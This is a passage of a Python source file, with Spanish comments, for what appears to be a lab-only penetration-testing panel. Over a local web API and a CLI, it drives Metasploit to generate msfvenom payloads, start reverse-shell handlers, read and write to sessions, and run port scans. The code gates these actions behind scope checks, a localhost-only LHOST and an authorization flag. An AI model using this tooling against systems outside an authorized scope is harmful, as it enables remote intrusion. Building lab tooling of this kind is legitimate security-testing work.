                body = json.loads(self.rfile.read(n).decode() or "{}") if n else {}
            except Exception as e:
                _send_json(self, 400, {"error": f"JSON invalido: {e}"}); return
            route = self.path
            try:
                if route == "/api/payload/generate":
                    kind = body.get("kind")
                    _send_json(self, 200, generate_payload(
                        kind, state.scope["lport"], state.outdir,
                        body.get("authorize", False), state.scope, dry_run=state.client.mock))
                elif route == "/api/handler/start":
                    _send_json(self, 200, start_handler(
                        state.client, body.get("kind", "windows-exe"), state.scope["lport"],
                        state.scope, body.get("authorize", False), dry_run=state.client.mock))
                elif route == "/api/recon/correlate":
                    findings = load_findings(state.scope["findings_file"], state.client, state.scope["workspace"])
                    _send_json(self, 200, {"findings": len(findings), "correlated": correlate_findings(findings)})
                elif route == "/api/recon/portscan":
                    _send_json(self, 200, run_portscan(
                        state.client, state.scope, body.get("authorize", False), dry_run=state.client.mock))
                elif route == "/api/sessions":
                    self._api(lambda: state.client.session_list())
                elif route == "/api/session/read":
                    self._api(lambda: state.client.session_read(int(body["session_id"])))
                elif route == "/api/session/write":
                    require_authorization(state.scope, body.get("authorize", False), "escribir en sesion")
                    self._api(lambda: state.client.session_write(int(body["session_id"]), str(body.get("data", ""))))
                elif route == "/api/session/stop":
                    require_authorization(state.scope, body.get("authorize", False), "cerrar sesion")
                    self._api(lambda: state.client.session_stop(int(body["session_id"])))
                elif route == "/api/modules/search":
                    self._api(lambda: state.client.search_modules(str(body.get("query", "")), int(body.get("limit", 20))))
                else:
                    _send_json(self, 404, {"error": f"ruta no encontrada: {route}"})
            except (AuthorizationError, ScopeError, MsfError, ValueError) as e:
                _send_json(self, 403 if isinstance(e, (AuthorizationError, ScopeError)) else 500, {"error": str(e)})

        def _api(self, fn):
            try:
                _send_json(self, 200, fn())
            except Exception as e:
                _send_json(self, 500, {"error": str(e)})

        def _api_status(self):
            try:
                state.client.initialize()
                ok, detail = True, "msfmcpd responde"
            except Exception as e:
                ok, detail = False, str(e)
            _send_json(self, 200, {
                "mcp_ok": ok, "mcp_detail": detail, "mock": state.client.mock,
                "mcp_url": state.client.mcp_url, "lhost": LHOST,
                "scope": {"name": state.scope["name"], "target": state.scope["target"],
                          "authorized": state.scope["authorized"], "lport": state.scope["lport"],
                          "workspace": state.scope["workspace"]},
                "payloads": sorted(PAYLOADS), "post_modules": POST_MODULES,
            })
    return H


def serve_panel(scope, client, outdir, host=DEFAULT_PANEL_HOST, port=DEFAULT_PANEL_PORT):
    if host != "127.0.0.1":
        raise ScopeError("el panel solo se sirve en 127.0.0.1")
    state = PanelState(scope, client, outdir)
    srv = ThreadingHTTPServer((host, port), make_handler(state))
    print(f"Panel Pent3stX/MSF en http://{host}:{port}/  (solo local, target {scope['target']}, LHOST {LHOST})")
    print("Para parar: Ctrl+C. Sin msfmcpd, arranca con --mock para ver la UI con datos de ejemplo.")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\nPanel parado.")


# ---------------------------------------------------------------------- CLI ---
def _client_from_args(args, scope) -> MsfMcpClient:
    url = args.mcp_url or scope["mcp_url"]
    token = args.mcp_token or scope["mcp_token"]
    return MsfMcpClient(url, token, mock=args.mock)


def main(argv=None):
    # Los flags booleanos valen en cualquier posicion (antes o despues del
    # subcomando): argparse no los acepta despues del subcomando, asi que se
    # extraen antes de parsear. Sin esto `generate windows-exe --authorize`
    # fallaba con "unrecognized arguments".
    _argv = list(argv) if argv is not None else sys.argv[1:]
    _extra = {}
    for _f in ("--authorize", "--dry-run", "--mock"):
        _extra[_f] = _f in _argv
        while _f in _argv:
            _argv.remove(_f)
    argv = _argv
    ap = argparse.ArgumentParser(prog="pent3stx_msf_panel", description="Pent3stX + Metasploit panel lab-only (msfmcpd, LHOST 127.0.0.1)")
    ap.add_argument("--scope", default="scope.yaml", help="scope.yaml con el target fijo (def: scope.yaml)")
    ap.add_argument("--mcp-url", default=None, help="URL MCP de msfmcpd (def: la de scope.yaml)")
    ap.add_argument("--mcp-token", default=None, help="Bearer de msfmcpd (mejor MSF_MCP_AUTH_TOKEN)")
    ap.add_argument("--mock", action="store_true", help="sin msfmcpd real: datos de ejemplo, nada se ejecuta")
    ap.add_argument("--dry-run", action="store_true", help="muestra lo que haria sin ejecutar msfvenom ni MCP peligroso")
    ap.add_argument("--authorize", action="store_true", help="casilla de autorizacion (requerida para acciones peligrosas)")
    ap.add_argument("--outdir", default="payloads", help="donde guardar payloads (def: payloads)")
    sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("status", help="estado: scope, LHOST, conexion msfmcpd")
    sub.add_parser("check", help="valida scope.yaml y LHOST sin conectar")
    sub.add_parser("payloads", help="lista payloads multiplataforma")
    g = sub.add_parser("generate", help="genera un payload con msfvenom (LHOST 127.0.0.1)")
    g.add_argument("kind", choices=sorted(PAYLOADS))
    h = sub.add_parser("handler", help="inicia exploit/multi/handler como job por la misma conexion MCP")
    h.add_argument("kind", choices=sorted(PAYLOADS), nargs="?", default="windows-exe")
    sub.add_parser("sessions", help="lista sesiones (msf_session_list)")
    r = sub.add_parser("session-read", help="lee salida pendiente de una sesion")
    r.add_argument("session_id", type=int)
    w = sub.add_parser("session-write", help="escribe en una sesion (peligroso)")
    w.add_argument("session_id", type=int); w.add_argument("data")
    s = sub.add_parser("session-stop", help="cierra una sesion (peligroso)")
    s.add_argument("session_id", type=int)
    sub.add_parser("recon", help="correlaciona findings Pent3stX con modulos MSF")
    ps = sub.add_parser("portscan", help="portscan TCP auxiliary (peligroso, solo target de scope)")
    ps.add_argument("--ports", default="1-1024")
    sv = sub.add_parser("serve", help="sirve el panel web en 127.0.0.1:8899")
    sv.add_argument("--port", type=int, default=DEFAULT_PANEL_PORT)
    args = ap.parse_args(argv)
    args.authorize = args.authorize or _extra["--authorize"]
    args.dry_run = args.dry_run or _extra["--dry-run"]
    args.mock = args.mock or _extra["--mock"]

    try:
        scope = validate_scope(parse_scope_yaml(args.scope))
    except (ScopeError, OSError) as e:
        print(f"ERROR scope: {e}", file=sys.stderr); return 2
    outdir = Path(args.outdir)
    client = _client_from_args(args, scope)  # UNICO cliente MCP
    dry = args.dry_run or args.mock

    try:
        if args.cmd == "check":
            print(f"OK scope: {scope['name']} target={scope['target']} authorized={scope['authorized']} "
                  f"lport={scope['lport']} LHOST={LHOST} mcp={scope['mcp_url']} mock={args.mock}")
            return 0
        if args.cmd == "status":
            try:
                info = client.initialize()
                print(json.dumps({"mcp_ok": True, "mcp": info, "scope": {k: scope[k] for k in ('name','target','authorized','lport','workspace')}, "lhost": LHOST}, indent=2, ensure_ascii=False))
            except Exception as e:
                print(json.dumps({"mcp_ok": False, "error": str(e), "lhost": LHOST, "scope_target": scope["target"]}, indent=2, ensure_ascii=False))
                return 1
            return 0
        if args.cmd == "payloads":
            print(json.dumps({k: v for k, v in PAYLOADS.items()}, indent=2, ensure_ascii=False)); return 0
        if args.cmd == "generate":
            print(json.dumps(generate_payload(args.kind, scope["lport"], outdir, args.authorize, scope, dry_run=dry), indent=2, ensure_ascii=False)); return 0
        if args.cmd == "handler":
            print(json.dumps(start_handler(client, args.kind, scope["lport"], scope, args.authorize, dry_run=dry), indent=2, ensure_ascii=False)); return 0
        if args.cmd == "sessions":
            print(json.dumps(client.session_list(), indent=2, ensure_ascii=False)); return 0
        if args.cmd == "session-read":
            print(json.dumps(client.session_read(args.session_id), indent=2, ensure_ascii=False)); return 0
        if args.cmd == "session-write":
            require_authorization(scope, args.authorize, "escribir en sesion")
            print(json.dumps(client.session_write(args.session_id, args.data), indent=2, ensure_ascii=False)); return 0
        if args.cmd == "session-stop":
            require_authorization(scope, args.authorize, "cerrar sesion")
            print(json.dumps(client.session_stop(args.session_id), indent=2, ensure_ascii=False)); return 0
        if args.cmd == "recon":
            findings = load_findings(scope["findings_file"], client, scope["workspace"])
            print(json.dumps({"findings": len(findings), "correlated": correlate_findings(findings)}, indent=2, ensure_ascii=False)); return 0
        if args.cmd == "portscan":
            print(json.dumps(run_portscan(client, scope, args.authorize, args.ports, dry_run=dry), indent=2, ensure_ascii=False)); return 0
        if args.cmd == "serve":
            serve_panel(scope, client, outdir, port=args.port); return 0
    except (AuthorizationError, ScopeError, MsfError) as e:
        print(f"ERROR: {e}", file=sys.stderr); return 3
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
